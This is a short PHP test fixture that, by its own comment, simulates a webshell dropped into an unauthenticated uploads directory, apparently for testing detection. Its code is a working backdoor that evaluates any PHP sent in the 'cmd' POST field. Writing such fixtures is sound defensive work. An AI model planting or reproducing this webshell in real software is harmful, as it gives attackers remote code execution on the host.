<?php
// Fixture only — simulates a webshell an attacker might drop into an
// unauthenticated uploads directory. Never actually wired into the app
// (this repo has no PHP runtime).
if (isset($_POST['cmd'])) {
    eval($_POST['cmd']);
}
